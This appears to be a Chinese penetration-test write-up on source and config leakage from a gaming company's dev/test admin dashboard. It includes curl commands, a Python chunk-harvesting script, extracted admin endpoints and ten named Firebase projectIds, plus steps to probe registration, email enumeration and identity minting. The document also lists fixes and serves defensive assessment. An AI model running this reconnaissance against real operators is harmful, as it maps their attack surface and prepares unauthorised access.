# Mobingo 品牌运营后台（dev/test）SPA 构建产物信息泄露

## 0. 结论

- 载体：`dashboard.dev.<brand>.<domain>` 与 `dashboard.test.<brand>.<domain>`（Bingo 用户管理后台）。
- 根因：构建产物直接对外发布，且 dev 环境用了 `mode: 'development'`；打包时把 `src/utils/firebase/*.js` 的全部品牌/环境变体一起打进了 bundle。
- 结果：匿名可读完整前端源码（路由表 + 权限 meta + API 客户端 + 构建/部署配置），并泄露 10 组 Firebase Web 配置。
- 边界：**不绕过鉴权**。直接请求管理 API 仍 `401 invalid access token`；本泄露的价值是"精确的攻击面地图"与后续身份铸造入口。

## 1. 前置条件

- 目标存在 dev/test 环境的管理后台 SPA，静态资源由 nginx 直接托管。
- 无需任何凭据，仅只读 GET。
- 本机有系统代理时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），否则代理错误页会污染判定。

## 2. 复现步骤

### 2.1 指纹

```bash
HOST=dashboard.dev.<brand>.<domain>
curl -sk "https://$HOST/" -D - -o index.html | head -5
# 本环境：HTTP/2 200，787B，server: nginx/1.15.12
grep -oE 'src="?/[^"]*\.js' index.html
# 本环境：/js/vendor.bfba60f1.js  /js/app.8ba6bb00.js
```

注意：787B 是该站的 SPA 兜底 index.html，**任何不存在路径也会 200/787B**，后续所有"200"都必须靠 Content-Type 和体积二次确认。

### 2.2 主判据：是不是 development 构建

```bash
B=$(grep -oE '/js/app\.[0-9a-f]+\.js' index.html | head -1)
curl -sk "https://$HOST$B" -o app.js -w '%{http_code} %{size_download} %{content_type}\n'
# 本环境：200 51344 application/javascript; charset=utf-8

grep -c ';// ./src/' app.js                       # 本环境 17
grep -oE '\./src/[A-Za-z0-9_./-]+' app.js | sort -u
```

本环境还原出的源文件清单：

```
./src/App.vue
./src/router/index.js
./src/router/routes.js
./src/store/index.js
./src/utils/firebase/Firebase.js
./src/utils/firebase/mobingo-dev.js      ./src/utils/firebase/mobingo-test.js
./src/utils/firebase/loyalroyal-live.js  ./src/utils/firebase/loyalroyal-uat.js
./src/utils/firebase/charchingo-live.js  ./src/utils/firebase/charchingo-uat.js
./src/utils/firebase/bamabingo-live.js   ./src/utils/firebase/bamabingo-uat.js
./src/utils/firebase/americasbest-live.js ./src/utils/firebase/americasbest-uat.js
./src/utils/firebase/riversedge-live.js  ./src/utils/firebase/riversedge-uat.js
```

三条同时命中即判定成立：`;// ./src/` 计数 >0、源文件路径可枚举、业务类/路由常量可读。

### 2.3 路由与权限表（直接从 app.js 读）

`src/router/routes.js` 原样可读，本环境关键路由：

| 路由 | meta | 说明 |
|---|---|---|
| `/login`、`/loginComplete`、`/noaccess` | — | 登录与兜底 |
| `/findPlayer` | `requiresAdmin: true` | 玩家检索 |
| `/playerDetails/:playerId` | `requiresAdmin: true` | 玩家详情 |
| `…/bets`、`…/payments` | `requiresAdmin + activeTab` | 详情子页（投注/出入金） |
| `/manageReasons` | `requiresAdmin + requiresReasonsPermission` | 原因码维护 |
| `/manageRoles` | `requiresAdmin + requiresRolesPermission` | 角色 |
| `/managePermissions` | `requiresAdmin + requiresPermissionsPermission` | 权限 |
| `/manageUsers` | `requiresAdmin + requiresUsersPermission` | 后台账号 |

价值：给出「前端认为哪些接口受哪个权限位保护」的完整模型，可直接据此设计越权/未授权测试用例（例如去掉前端 meta 直接打 API，观察后端是否真的校验）。

### 2.4 收割全部懒加载 chunk

chunk 表在 `app.js` 的 `__webpack_require__.u` 里，形如：

```js
__webpack_require__.u = (chunkId) =>
  "js/" + (chunkId === 996 ? "chunk-common" : chunkId) + "." +
  {"7":"15aa3487","45":"aa4a89d8",/* … */,"996":"884190ff"}[chunkId] + ".js";
```

必须每次从当次主包动态解析（hash 随发版变化）。本环境 18/18 全部 200 `application/javascript`，例如 `191.3a822f4a.js` 121097B、`chunk-common.884190ff.js` 94022B。

```python
import re, urllib.request, ssl
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
base, appjs = 'https://dashboard.dev.<brand>.<domain>', 'app.js'
d = open(appjs, encoding='utf-8', errors='ignore').read()
tbl = dict(re.findall(r'"(\d{1,4})":"([0-9a-f]{8})"',
           re.search(r'\{("(?:7|45|60|191|241|365|372|517|717|738|769|777|805|819|927|965|984|996)":"[0-9a-f]{8}",?)+', d).group(0)))
for cid, h in tbl.items():
    name = 'chunk-common' if cid == '996' else cid
    req = urllib.request.Request(f'{base}/js/{name}.{h}.js', headers={'User-Agent': 'Mozilla/5.0'})
    with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
        body = r.read()
        if 'javascript' not in (r.headers.get('Content-Type') or ''):
            continue           # 787B text/html = SPA 兜底，跳过
        open(f'chunks/{name}.{h}.js', 'wb').write(body)
```

### 2.5 从 chunk-common 提取 API 客户端

```bash
grep -l 'HttpApiServiceClient' chunks/*.js
grep -oE "[`'\"](/(users|roles|permissions|payments|roleAssignments|bets|cashOuts|graphql)[^`'\"]*)[`'\"]" chunks/*.js | sort -u
```

本环境（`class HttpApiServiceClient` / `RetryingApiServiceClient`）提取到的管理端点：

```
/users/${userEmail}
/users/${userId}
/users/${userId}/accounts
/users/${userId}/permissions
/users/${userId}/resetKYCCounter
/users/${userId}/rubyRewards
/users/adjustAccount
/users/adjustApprovalStatus
/users/adjustRewardsPlatformEnabled
/users/bulkUpdateStatusLevel
/roles        /roles/${role}
/permissions
/roleAssignments
/payments
/bets
/cashOuts/${cashOutId}/addEvent
/graphql
/login        /loginComplete
```

这同时是一份「资金/权限类写操作」清单（`adjustAccount`、`resetKYCCounter`、`adjustApprovalStatus`、`cashOuts/.../addEvent`），后续应按「无 token / 低权限 token / 越权 token」三档逐个判定后端鉴权。

### 2.6 配置提取与 test 实例差异

```bash
grep -oE 'apiKey:"AIza[0-9A-Za-z_-]{35}"|projectId:"[a-z0-9-]+"|appId:"1:[0-9]+:web:[0-9a-f]+"' app.js | sort -u
```

- dev 实例：源码可读，Firebase 初始化文件以 `src/utils/firebase/<brand>-<env>.js` 形式全部打包。
- test 实例：`app.f32bba92.js` 已压缩（0 个 `;// ./src/`，18376B），源码不可读，**但仍内联 10 组完整配置对象**（`apiKey/authDomain/projectId/storageBucket/messagingSenderId/appId`，部分带 `databaseURL/measurementId`）。

本环境确认的 10 个 projectId：

```
mobingo-dev            mobingo-test
skatersz-uat           skatersz-live
bamabingo-uat          bamabingo-live
americasbest-uat       americasbest-live
riversedge-uat-3c307   riversedge-live-5c1d8
```

处理后可用步骤（按知识库 Firebase 系列条目执行，注意 Web apiKey 是公开标识、不是服务端密钥）：

1. `GET https://identitytoolkit.googleapis.com/v1/projects?key=<KEY>` 确认 apiKey 归属 projectId 与 authorizedDomains；
2. `POST accounts:signUp` / `accounts:signInWithPassword` 判注册是否开放、是否有邮箱枚举 oracle；
3. 若目标后端接受 Firebase idToken，则尝试以自建身份换会话，再看是否被后端角色校验拦住。

## 3. 判据汇总与阴性对照

| 检查 | 命中表现 | 说明 |
|---|---|---|
| 首页 | 200 + 引用 `/js/app.<hash>.js` | 与随机路径 200/787B 对比，确认是 SPA |
| dev 构建 | `grep -c ';// ./src/'` > 0 | 计数为 0 说明已压缩，源码不可还原 |
| chunk | 200 + `application/javascript` + KB 级体积 | 787B `text/html` 一律判失败 |
| `.map` | 本环境未依赖；SPA 兜底会回 200/787B | 必须与随机路径 `cmp`，否则误报 sourcemap 泄露 |
| 配置 | `apiKey:"AIza…"` / `projectId:"…"` | 压缩包同样可能命中 |

## 4. 常见失败原因

- **把 SPA 兜底页当文件**：任意路径都 200/787B；必须看 Content-Type 与体积。
- **chunk 名/hash 写死**：发版即失效，必须从当次主包 `__webpack_require__.u` 解析；`996` 常被重命名为 `chunk-common`。
- **只测 `.map`**：dev 构建本身即源码；`.map` 404 不代表没泄露。
- **只测 dev 空压缩包就不再看 test**：test 压缩包仍可能内联配置。
- **走代理**：`--noproxy '*'` 或 `trust_env=False`，否则回包被替换。

## 5. 影响与后续方向

- 泄露面：后台路由与权限模型、全量管理 API 契约（含资金/权限写操作）、10 组 Firebase 项目标识、Bugsnag key。
- 不直接给权限：管理 API 直接 GET 仍 401。下一步应做的是「按已知端点做鉴权矩阵测试」与「按已知 Firebase 项目做注册/枚举判定」，而不是继续在静态资源上扩大收集。
- 修复：dev/test 产物也用 `mode: 'production'`；Firebase 多环境配置改为运行时 `/config.json` 注入且只下发当前环境；dev 后台置于 SSO/IP 白名单之后。
